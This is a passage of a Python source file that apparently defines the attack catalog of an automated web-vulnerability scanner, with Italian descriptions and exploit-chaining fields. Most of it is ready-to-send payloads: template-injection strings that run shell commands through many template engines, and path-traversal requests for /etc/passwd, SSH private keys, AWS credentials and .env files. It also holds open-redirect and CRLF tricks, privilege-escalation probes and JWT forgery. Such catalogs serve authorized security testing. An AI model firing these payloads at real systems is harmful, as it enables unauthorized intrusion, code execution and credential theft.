    v("Anchor clobbers window.location", "GET", "{target}{endpoint}?name=location", "dom_event_observed", "dom_mutation:location", "location", "Anchor clobbers location.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=location")),
    v("Named form clobbers document.body", "GET", "{target}{endpoint}?name=body", "dom_event_observed", "dom_mutation:body", "body", "Form clobbers body.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=body")),
    v("DOM clobbering bypasses sanitizer", "GET", "{target}{endpoint}?name=" + MARK, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Clobbering bypassa sanitizer.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=" + MARK)),
    v("Clobbered attribute drives script src", "GET", "{target}{endpoint}?id=cfg&name=src", "dom_event_observed", "network_request:" + MARK, MARK, "Attributo clobberato guida src.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?id=cfg&name=src")),
    v("Clobbered form action redirects", "GET", "{target}{endpoint}?name=login&action=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Form action clobberato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=login&action=" + MARK)),
    v("Nested forms property chain", "GET", "{target}{endpoint}?id=a&name=b", "dom_event_observed", "dom_mutation:a", "a b", "Form annidati.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?id=a&name=b")),
    v("Clobbered window.top breaks frame-busting", "GET", "{target}{endpoint}?name=top", "dom_event_observed", "dom_mutation:top", "top", "window.top clobberato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=top")),
    v("Clobbered constructor", "GET", "{target}{endpoint}?name=constructor", "dom_event_observed", "dom_mutation:constructor", "constructor", "constructor clobberato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=constructor")),
]

WAVE2["postmessage_misconfig"] = [
    v("postMessage wildcard targetOrigin", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "targetOrigin wildcard.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Message handler no origin check", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Nessun controllo origin.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Origin check via includes", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Origin check via includes.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Origin check via endsWith", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Origin check via endsWith.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Source check only", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Solo source check.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Wildcard with session token", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Wildcard con token sessione.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Frame-to-frame relay", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Relay frame-to-frame.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("postMessage data in innerHTML", "GET", "{target}{endpoint}#" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Dati postMessage in innerHTML.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MTAG)),
    v("postMessage triggers navigation", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "postMessage comanda navigazione.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Sandboxed iframe allow-same-origin+scripts", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Iframe sandboxed.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Null origin accepted", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Origine null accettata.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("Stale handler after navigation", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Handler stale.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
]

WAVE2["service_worker_abuse"] = [
    v("SW registered from user-controlled scope", "GET", "{target}{endpoint}?sw=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "SW da scope controllato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?sw=" + MARK)),
    v("Cross-origin SW script via CORS", "GET", "{target}{endpoint}?sw=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "SW cross-origin via CORS.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?sw=" + MARK)),
    v("SW fetch interception", "GET", "{target}{endpoint}#intercept=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "SW intercetta fetch.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#intercept=" + MARK)),
    v("SW cache poisoning", "GET", "{target}{endpoint}#cache=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "SW cache poisoning.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#cache=" + MARK)),
    v("importScripts untrusted", "GET", "{target}{endpoint}?import=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "importScripts non fidato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?import=" + MARK)),
    v("SW bypasses CSP", "GET", "{target}{endpoint}?src=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "SW bypassa CSP.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?src=" + MARK)),
    v("BroadcastChannel exfil via SW", "GET", "{target}{endpoint}#ch=" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "BroadcastChannel exfil.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#ch=" + MARK)),
    v("SW skipWaiting", "GET", "{target}{endpoint}?force=1", "dom_event_observed", "console:" + MARK, MARK + " console", "SW skipWaiting.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?force=1")),
    v("Malicious SW responds to navigation", "GET", "{target}{endpoint}#nav=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "SW risponde a navigazioni.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#nav=" + MARK)),
    v("SW persists after logout", "GET", "{target}{endpoint}#persist=" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "SW persiste dopo logout.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#persist=" + MARK)),
]

WAVE2["websocket_abuse"] = [
    v("Cross-site WebSocket hijacking", "GET", "{target}{endpoint}#" + MARK, "diff_between_requests", "il messaggio inviato da un contesto cross-origin senza token viene accettato", "", "CSWSH.", risk=5, conf=4),
    v("Missing origin validation on WS", "GET", "{target}{endpoint}#" + MARK, "diff_between_requests", "l'handshake con Origin del dominio attaccante riesce", "", "Origin non validato su WS.", risk=5, conf=4),
    v("WS message injection", "GET", "{target}{endpoint}#" + MARK, "body_contains", MARK, MARK, "Iniezione messaggio WS.", risk=4, conf=3),
    v("WS unauthorized subscription", "GET", "{target}{endpoint}#sub=" + MARK, "body_contains", MARK, MARK, "Sottoscrizione non autorizzata.", risk=4, conf=3),
    v("WS IDOR on object id", "GET", "{target}{endpoint}?id=" + MARK, "body_contains", MARK, MARK, "IDOR su WS.", risk=4, conf=4),
    v("WS frame masking bypass", "GET", "{target}{endpoint}#" + MARK, "body_contains", MARK, MARK, "Bypass masking frame.", risk=4, conf=3),
    v("WS binary frame smuggling", "GET", "{target}{endpoint}#" + MARK, "body_contains", MARK, MARK, "Smuggling frame binario.", risk=4, conf=3),
    v("WS subprotocol escalation", "GET", "{target}{endpoint}#proto=" + MARK, "body_contains", MARK, MARK, "Escalation sottoprotocollo.", risk=4, conf=3),
    v("WS ping flood", "GET", "{target}{endpoint}#ping=" + MARK, "body_contains", MARK, MARK, "Ping flood.", risk=3, conf=3),
    v("WS message replay", "GET", "{target}{endpoint}#replay=" + MARK, "body_contains", MARK, MARK, "Replay messaggio.", risk=4, conf=3),
    v("WS compression extension", "GET", "{target}{endpoint}#zip=" + MARK, "body_contains", MARK, MARK, "Estensione compressione.", risk=4, conf=3),
    v("WS plain ws:// instead of wss://", "GET", "{target}{endpoint}#plain=" + MARK, "body_contains", MARK, MARK, "WS in chiaro.", risk=4, conf=3),
]

for _k, _vs in WAVE2.items():
    if _k in CATALOG:
        CATALOG[_k]["variants"].extend(_vs)
    else:
        CATALOG[_k] = {"post": "rce", "family": _k, "tags": [_k], "pp": {}, "variants": _vs}

print("WAVE2_LOADED")

CATALOG["credential_leak"] = {
    "post": "priv_esc",
    "family": "credential_disclosure",
    "tags": ["credential", "disclosure", "secret"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Credential in JavaScript bundle", "GET", "{target}{endpoint}", "body_regex", r"(?i)(password|api_key|secret|token)\s*[:=]\s*['\"][^'\"]{6,}['\"]", "api_key: \"secret123\"", "Credenziale hardcoded in JS.", risk=5, conf=4),
        v("Credential in HTML comment", "GET", "{target}{endpoint}", "body_regex", r"(?i)<!--.*(password|secret|token).*-->", "<!-- password: hunter2secret -->", "Credenziale in commento HTML.", risk=4, conf=3),
        v("Credential in source map", "GET", "{target}{endpoint}.map", "body_contains", "sourcesContent", "sourcesContent", "Source map con codice sorgente e secret.", risk=4, conf=3),
        v("Credential in git history", "GET", "{target}/.git/HEAD", "body_contains", "ref:", "ref: refs/heads/main", "Repository git esposto.", risk=5, conf=4),
        v("Credential in environment file", "GET", "{target}/.env", "body_contains", "DB_PASSWORD", "DB_PASSWORD=secret", "File .env esposto.", risk=5, conf=4),
        v("Credential in backup file", "GET", "{target}{endpoint}.bak", "body_contains", "password", "password=secret", "Backup con credenziali.", risk=4, conf=3),
        v("Credential in config file", "GET", "{target}/config.yml", "body_contains", "password", "password: secret", "Config con credenziali.", risk=4, conf=3),
        v("Credential in log file", "GET", "{target}/logs/app.log", "body_contains", "password", "password=secret", "Log con credenziali.", risk=4, conf=3),
        v("Credential in swagger docs", "GET", "{target}/swagger.json", "body_contains", "securityDefinitions", "securityDefinitions", "Swagger con scheme di sicurezza.", risk=3, conf=3),
        v("Credential via error message", "GET", "{target}{endpoint}", "body_regex", r"(?i)(stack trace|traceback).*(password|secret|token)", "Traceback: password=secret", "Credenziale in stack trace.", risk=4, conf=3),
        v("Credential in docker-compose", "GET", "{target}/docker-compose.yml", "body_contains", "environment", "environment:\n  - DB_PASS=secret", "Docker compose con secret.", risk=5, conf=4),
        v("Credential in Kubernetes secret yaml", "GET", "{target}/secret.yaml", "body_contains", "data:", "data:\n  password: c2VjcmV0", "Secret Kubernetes base64.", risk=5, conf=4),
        v("Credential via GraphQL introspection", "POST", "{target}{endpoint}", "body_contains", "__schema", "__schema", "Introspection GraphQL con tipi sensibili.", risk=3, conf=3),
        v("Credential in robots.txt", "GET", "{target}/robots.txt", "body_contains", "Disallow:", "Disallow: /admin", "Robots.txt con path sensibili.", risk=2, conf=3),
        v("Credential in sitemap", "GET", "{target}/sitemap.xml", "body_contains", "<loc>", "<loc>https://example.com/admin</loc>", "Sitemap con path sensibili.", risk=2, conf=3),
    ],
}

CATALOG["priv_esc"] = {
    "post": "rce",
    "family": "privilege_escalation",
    "tags": ["priv-esc", "authorization", "role"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Mass assignment role escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Assegnazione massiva del campo role.", risk=5, conf=4),
        v("Parameter pollution role escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "HPP sul campo role.", risk=5, conf=4),
        v("JWT claim manipulation role escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Manipolazione del claim role nel JWT.", risk=5, conf=4),
        v("Cookie role tampering", "GET", "{target}{endpoint}", "body_contains", "admin", "admin", "Tampering del cookie role.", risk=5, conf=4),
        v("Hidden field role escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Campo hidden role nel form.", risk=4, conf=3),
        v("GraphQL mutation role escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mutazione GraphQL per cambio ruolo.", risk=5, conf=4),
        v("API version downgrade priv esc", "GET", "{target}{endpoint}?v=1", "body_contains", "admin", "admin", "Downgrade API per bypassare controllo ruolo.", risk=4, conf=3),
        v("Race condition role escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Race condition su cambio ruolo.", risk=5, conf=3),
        v("Direct object reference to admin panel", "GET", "{target}{endpoint}/admin", "status_code", "200", "200", "Accesso diretto al pannello admin.", risk=5, conf=4),
        v("Path traversal to admin endpoint", "GET", "{target}{endpoint}?path=../admin", "status_code", "200", "200", "Traversal verso endpoint admin.", risk=4, conf=3),
        v("HTTP method override priv esc", "POST", "{target}{endpoint}", "status_code", "200", "200", "Override metodo per bypassare controllo.", risk=4, conf=3),
        v("Header injection priv esc", "GET", "{target}{endpoint}", "status_code", "200", "200", "Iniezione header per bypassare controllo.", risk=4, conf=3),
        v("Session fixation priv esc", "GET", "{target}{endpoint}", "status_code", "200", "200", "Fissazione sessione per priv esc.", risk=5, conf=4),
        v("OAuth scope escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Escalation scope OAuth.", risk=5, conf=4),
        v("SAML attribute injection", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Iniezione attributo SAML.", risk=5, conf=4),
    ],
}

CATALOG["open_redirect"] = {
    "post": "credential_leak",
    "family": "open_redirect",
    "tags": ["open-redirect", "phishing", "oauth"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Basic open redirect", "GET", "{target}{endpoint}?{param}=https://example.com", "status_code", "302", "302", "Redirect verso dominio esterno.", risk=3, conf=4),
        v("Open redirect with protocol-relative URL", "GET", "{target}{endpoint}?{param}=//example.com", "status_code", "302", "302", "URL protocol-relative.", risk=3, conf=3),
        v("Open redirect with backslash", "GET", "{target}{endpoint}?{param}=https://example.com\\example.com", "status_code", "302", "302", "Backslash per confondere il parser.", risk=3, conf=3),
        v("Open redirect with @-trick", "GET", "{target}{endpoint}?{param}=https://trusted.com@example.com", "status_code", "302", "302", "@ per nascondere l'host reale.", risk=3, conf=3),
        v("Open redirect via path traversal", "GET", "{target}{endpoint}?{param}=https://example.com/../trusted.com", "status_code", "302", "302", "Traversal nel path del redirect.", risk=3, conf=3),
        v("Open redirect via fragment", "GET", "{target}{endpoint}?{param}=https://example.com#trusted.com", "status_code", "302", "302", "Frammento per confondere il filtro.", risk=3, conf=3),
        v("Open redirect via data URL", "GET", "{target}{endpoint}?{param}=data:text/html;base64,", "status_code", "302", "302", "Redirect verso data URL.", risk=4, conf=3),
        v("Open redirect via javascript URL", "GET", "{target}{endpoint}?{param}=javascript:alert(1)", "status_code", "302", "302", "Redirect verso javascript URL.", risk=4, conf=3),
        v("Open redirect in OAuth redirect_uri", "GET", "{target}{endpoint}?redirect_uri=https://example.com", "status_code", "302", "302", "Redirect_uri non validato in OAuth.", risk=4, conf=4),
        v("Open redirect in login next param", "GET", "{target}{endpoint}?next=https://example.com", "status_code", "302", "302", "Parametro next non validato.", risk=3, conf=4),
        v("Open redirect in return URL", "GET", "{target}{endpoint}?returnUrl=https://example.com", "status_code", "302", "302", "ReturnUrl non validato.", risk=3, conf=4),
        v("Open redirect in continue param", "GET", "{target}{endpoint}?continue=https://example.com", "status_code", "302", "302", "Continue non validato.", risk=3, conf=4),
        v("Open redirect with double slash", "GET", "{target}{endpoint}?{param}=https:///example.com", "status_code", "302", "302", "Tripla slash per bypass.", risk=3, conf=3),
        v("Open redirect with unicode", "GET", "{target}{endpoint}?{param}=https://example.com/%E2%80%8B", "status_code", "302", "302", "Carattere unicode invisibile per bypass.", risk=3, conf=3),
        v("Open redirect with CRLF", "GET", "{target}{endpoint}?{param}=https://example.com%0d%0aLocation: https://evil.com", "status_code", "302", "302", "CRLF per iniezione header.", risk=4, conf=3),
    ],
}

CATALOG["ssti"] = {
    "post": "rce",
    "family": "server_side_template_injection",
    "tags": ["ssti", "template", "rce"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("SSTI basic math probe", "GET", "{target}{endpoint}?{param}={{7*7}}", "body_contains", "49", "49", "Probe matematico per SSTI.", risk=4, conf=4),
        v("SSTI Jinja2 config leak", "GET", "{target}{endpoint}?{param}={{config}}", "body_contains", "SECRET_KEY", "SECRET_KEY", "Leak di config Jinja2.", risk=5, conf=4),
        v("SSTI Jinja2 RCE via globals", "GET", "{target}{endpoint}?{param}={{''.__class__.__mro__}}", "body_contains", "object", "object", "Accesso a __mro__ per RCE.", risk=5, conf=3),
        v("SSTI Twig RCE", "GET", "{target}{endpoint}?{param}={{_self.env.registerUndefinedFilterCallback(\"exec\")}}", "body_contains", MARK, MARK, "RCE via Twig filter callback.", risk=5, conf=3),
        v("SSTI Freemarker RCE", "GET", "{target}{endpoint}?{param}=<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}", "body_contains", "uid=", "uid=", "RCE via Freemarker Execute.", risk=5, conf=3),
        v("SSTI Velocity RCE", "GET", "{target}{endpoint}?{param}=#set($x='')$x.getClass().forName('java.lang.Runtime')", "body_contains", "Runtime", "Runtime", "RCE via Velocity.", risk=5, conf=3),
        v("SSTI Smarty RCE", "GET", "{target}{endpoint}?{param}={php}echo `id`{/php}", "body_contains", "uid=", "uid=", "RCE via Smarty php tag.", risk=5, conf=3),
        v("SSTI Pebble RCE", "GET", "{target}{endpoint}?{param}={{ var exp = \"\".getClass().forName(\"javax.script.ScriptEngineManager\") }}", "body_contains", "ScriptEngineManager", "ScriptEngineManager", "RCE via Pebble.", risk=5, conf=3),
        v("SSTI Mako RCE", "GET", "{target}{endpoint}?{param}=${__import__('os').system('id')}", "body_contains", "uid=", "uid=", "RCE via Mako.", risk=5, conf=3),
        v("SSTI EJS RCE", "GET", "{target}{endpoint}?{param}=<%= process.mainModule.require('child_process').execSync('id') %>", "body_contains", "uid=", "uid=", "RCE via EJS.", risk=5, conf=3),
        v("SSTI Handlebars RCE", "GET", "{target}{endpoint}?{param}={{#with \"s\" as |string|}}{{#with \"e\"}}{{/with}}{{/with}}", "body_contains", MARK, MARK, "RCE via Handlebars helper.", risk=5, conf=3),
        v("SSTI Pug RCE", "GET", "{target}{endpoint}?{param}=- var x = require('child_process').execSync('id')", "body_contains", "uid=", "uid=", "RCE via Pug.", risk=5, conf=3),
        v("SSTI Nunjucks RCE", "GET", "{target}{endpoint}?{param}={{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id')\")()}}", "body_contains", "uid=", "uid=", "RCE via Nunjucks.", risk=5, conf=3),
        v("SSTI ERB RCE", "GET", "{target}{endpoint}?{param}=<%= system('id') %>", "body_contains", "uid=", "uid=", "RCE via ERB.", risk=5, conf=3),
        v("SSTI Blade RCE", "GET", "{target}{endpoint}?{param}={{php}} echo shell_exec('id'); {{/php}}", "body_contains", "uid=", "uid=", "RCE via Blade.", risk=5, conf=3),
    ],
}

CATALOG["info_disclosure"] = {
    "post": "credential_leak",
    "family": "information_disclosure",
    "tags": ["info-disclosure", "recon", "debug"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Info disclosure to NoSQL injection via JSON endpoint", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Endpoint JSON esposto: candidato NoSQL injection.", post="nosql_injection", post_detail="nosql_candidate_from_json_endpoint", risk=4, conf=3, pp={"endpoint": "regex:(?i)(json|api)"}),
        v("Info disclosure to OAuth misconfig via redirect_uri", "GET", "{target}{endpoint}?redirect_uri=" + MARK, "body_contains", MARK, MARK, "Endpoint OAuth con redirect_uri: candidato oauth_misconfig.", post="oauth_misconfig", post_detail="oauth_candidate_from_redirect_uri", risk=4, conf=3, pp={"endpoint": "regex:(?i)(oauth|authorize|callback)"}),
        v("Info disclosure to OAuth misconfig via client_id", "GET", "{target}{endpoint}?client_id=" + MARK, "body_contains", MARK, MARK, "Endpoint OAuth con client_id: candidato oauth_misconfig.", post="oauth_misconfig", post_detail="oauth_candidate_from_client_id", risk=4, conf=3, pp={"endpoint": "regex:(?i)(oauth|token)"}),
        v("Info disclosure to OAuth misconfig via state", "GET", "{target}{endpoint}?state=" + MARK, "body_contains", MARK, MARK, "Endpoint OAuth con state: candidato oauth_misconfig.", post="oauth_misconfig", post_detail="oauth_candidate_from_state", risk=4, conf=3, pp={"endpoint": "regex:(?i)(oauth|callback)"}),
        v("Info disclosure to session fixation via session id", "GET", "{target}{endpoint}?sid=" + MARK, "body_contains", MARK, MARK, "Endpoint con session id: candidato session_fixation.", post="session_fixation", post_detail="session_fixation_candidate_from_sid", risk=4, conf=3, pp={"endpoint": "regex:(?i)(login|session|auth)"}),
        v("Info disclosure to session fixation via cookie", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "Endpoint con cookie di sessione: candidato session_fixation.", post="session_fixation", post_detail="session_fixation_candidate_from_cookie", risk=4, conf=3, pp={"endpoint": "regex:(?i)(login|session)"}),
        v("Info disclosure to session fixation via token", "GET", "{target}{endpoint}?token=" + MARK, "body_contains", MARK, MARK, "Endpoint con token: candidato session_fixation.", post="session_fixation", post_detail="session_fixation_candidate_from_token", risk=4, conf=3, pp={"endpoint": "regex:(?i)(login|session|auth)"}),
        v("SQLi error to NoSQL injection via content-type switch", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Endpoint che accetta JSON: candidato NoSQL injection.", post="nosql_injection", post_detail="nosql_candidate_from_content_type", risk=4, conf=3, pp={"endpoint": "regex:(?i)(api|query)"}),
        v("Mass assignment to NoSQL injection", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Endpoint con mass assignment: candidato NoSQL.", post="nosql_injection", post_detail="nosql_candidate_from_mass_assignment", risk=4, conf=3, pp={"endpoint": "regex:(?i)(api|user)"}),
        v("Server version in header", "GET", "{target}{endpoint}", "header_present", "Server: regex:.+", "Server: Apache/2.4.41", "Versione server nell'header Server.", risk=2, conf=4),
        v("X-Powered-By header", "GET", "{target}{endpoint}", "header_present", "X-Powered-By: regex:.+", "X-Powered-By: PHP/7.4.3", "Framework nell'header X-Powered-By.", risk=2, conf=4),
        v("Debug mode enabled", "GET", "{target}{endpoint}", "body_contains", "DEBUG", "DEBUG=True", "Modalita debug attiva.", risk=3, conf=4),
        v("Stack trace on error", "GET", "{target}{endpoint}", "body_regex", r"(?i)(traceback|stack trace|at .+\(.+\))", "Traceback (most recent call last):", "Stack trace nella risposta di errore.", risk=3, conf=4),
        v("Directory listing", "GET", "{target}{endpoint}", "body_contains", "Index of", "Index of /var/www", "Directory listing abilitato.", risk=3, conf=4),
        v("Git config exposed", "GET", "{target}/.git/config", "body_contains", "[core]", "[core]\n  repositoryformatversion = 0", "File .git/config esposto.", risk=5, conf=4),
        v("Env file exposed", "GET", "{target}/.env", "body_contains", "APP_KEY", "APP_KEY=base64:...", "File .env esposto.", risk=5, conf=4),
        v("Backup file exposed", "GET", "{target}{endpoint}.bak", "status_code", "200", "200", "File di backup accessibile.", risk=4, conf=3),
        v("Phpinfo exposed", "GET", "{target}/phpinfo.php", "body_contains", "phpinfo()", "phpinfo()", "Phpinfo esposto.", risk=4, conf=4),
        v("Server status page", "GET", "{target}/server-status", "body_contains", "Apache Server Status", "Apache Server Status for", "Pagina server-status esposta.", risk=3, conf=3),
        v("Actuator endpoints", "GET", "{target}/actuator", "body_contains", "_links", "\"_links\":", "Endpoint Spring Boot Actuator.", risk=4, conf=4),
        v("GraphQL introspection", "POST", "{target}{endpoint}", "body_contains", "__schema", "__schema", "Introspection GraphQL abilitata.", risk=3, conf=4),
        v("Swagger UI", "GET", "{target}/swagger-ui.html", "body_contains", "Swagger", "Swagger UI", "Swagger UI esposto.", risk=2, conf=3),
        v("Admin panel discovery", "GET", "{target}/admin", "status_code", "200", "200", "Pannello admin raggiungibile.", risk=3, conf=3),
        v("Internal IP in response", "GET", "{target}{endpoint}", "body_regex", r"10\.[0-9]+\.[0-9]+\.[0-9]+|192\.168\.[0-9]+\.[0-9]+|172\.(1[6-9]|2[0-9]|3[01])\.[0-9]+\.[0-9]+", "10.0.0.1", "IP interno nella risposta.", risk=2, conf=3),
    ],
}

CATALOG["file_read"] = {
    "post": "credential_leak",
    "family": "file_read_disclosure",
    "tags": ["file-read", "lfi", "disclosure"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Read /etc/passwd", "GET", "{target}{endpoint}?{param}=../../../etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Lettura /etc/passwd.", risk=4, conf=4),
        v("Read /etc/hosts", "GET", "{target}{endpoint}?{param}=../../../etc/hosts", "body_contains", "localhost", "127.0.0.1 localhost", "Lettura /etc/hosts.", risk=2, conf=3),
        v("Read application config", "GET", "{target}{endpoint}?{param}=../../../app/config.php", "body_contains", "<?php", "<?php", "Lettura config applicativa.", risk=4, conf=3),
        v("Read SSH private key", "GET", "{target}{endpoint}?{param}=../../../home/user/.ssh/id_rsa", "body_contains", "BEGIN OPENSSH PRIVATE KEY", "-----BEGIN OPENSSH PRIVATE KEY-----", "Lettura chiave SSH privata.", risk=5, conf=3),
        v("Read AWS credentials", "GET", "{target}{endpoint}?{param}=../../../root/.aws/credentials", "body_contains", "aws_access_key_id", "aws_access_key_id = AKIA...", "Lettura credenziali AWS.", risk=5, conf=3),
        v("Read environment file", "GET", "{target}{endpoint}?{param}=../../../.env", "body_contains", "DB_PASSWORD", "DB_PASSWORD=secret", "Lettura .env.", risk=5, conf=4),
        v("Read database config", "GET", "{target}{endpoint}?{param}=../../../config/database.yml", "body_contains", "password", "password: secret", "Lettura config DB.", risk=5, conf=3),
        v("Read log file", "GET", "{target}{endpoint}?{param}=../../../var/log/app.log", "body_contains", "ERROR", "ERROR: something failed", "Lettura log applicativo.", risk=3, conf=3),
        v("Read proc self environ", "GET", "{target}{endpoint}?{param}=../../../proc/self/environ", "body_regex", r"(?i)(PATH=|HOME=|USER=)", "PATH=/usr/bin", "Lettura environ del processo.", risk=4, conf=3),
        v("Read proc self cmdline", "GET", "{target}{endpoint}?{param}=../../../proc/self/cmdline", "body_contains", "python", "python app.py", "Lettura cmdline del processo.", risk=3, conf=3),
        v("Read Windows win.ini", "GET", "{target}{endpoint}?{param}=..\\..\\..\\windows\\win.ini", "body_contains", "[fonts]", "[fonts]", "Lettura win.ini.", risk=3, conf=3),
        v("Read web.config", "GET", "{target}{endpoint}?{param}=../../../web.config", "body_contains", "<configuration>", "<configuration>", "Lettura web.config ASP.NET.", risk=4, conf=3),
        v("Read .htaccess", "GET", "{target}{endpoint}?{param}=../../../.htaccess", "body_contains", "RewriteEngine", "RewriteEngine On", "Lettura .htaccess.", risk=3, conf=3),
        v("Read source code via php filter", "GET", "{target}{endpoint}?{param}=php://filter/convert.base64-encode/resource=index", "body_regex", r"PD9waHA", "PD9waHA", "Lettura sorgente via php filter.", risk=4, conf=4),
        v("Read file via SSRF file://", "GET", "{target}{endpoint}?{param}=file:///etc/passwd", "body_contains", "root:x:0:0:", "root:x:0:0:", "Lettura file via SSRF file://.", risk=4, conf=4),
    ],
}

CATALOG["file_write"] = {
    "post": "rce",
    "family": "file_write",
    "tags": ["file-write", "upload", "rce"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Unrestricted file upload", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Upload di file senza restrizioni.", risk=5, conf=4),
        v("File upload with double extension", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Upload con doppia estensione.", risk=4, conf=3),
        v("File upload content-type bypass", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Bypass del content-type.", risk=4, conf=3),
        v("File upload null byte", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Upload con byte nullo nel nome.", risk=4, conf=3),
        v("File upload path traversal", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Upload con traversal nel path.", risk=5, conf=3),
        v("File upload to webroot", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Upload in webroot servito.", risk=5, conf=4),
        v("File upload SVG with XSS", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Upload SVG con payload XSS.", risk=4, conf=3),
        v("File upload HTML with XSS", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Upload HTML con payload XSS.", risk=4, conf=3),
        v("File upload polyglot", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Upload di file polyglot.", risk=4, conf=3),
        v("File upload zip slip", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Zip slip su estrazione.", risk=5, conf=3),
        v("File write via path traversal", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Scrittura file con traversal.", risk=5, conf=3),
        v("File write via LFI log poisoning", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Log poisoning per RCE via LFI.", post="rce", post_detail="rce_via_log_poisoning", risk=5, conf=3),
        v("File write via config overwrite", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Sovrascrittura config.", risk=5, conf=3),
        v("File write via template injection", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Scrittura template per RCE.", risk=5, conf=3),
        v("File write via cron job", "POST", "{target}{endpoint}", "status_code", "200,201", "200", "Scrittura cron job per RCE.", risk=5, conf=3),
    ],
}

CATALOG["jwt_forge"] = {
    "post": "auth_bypass",
    "family": "jwt_manipulation",
    "tags": ["jwt", "forge", "auth-bypass"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("JWT alg none", "GET", "{target}{endpoint}", "status_code", "200", "200", "JWT con alg=none accettato.", risk=5, conf=4),
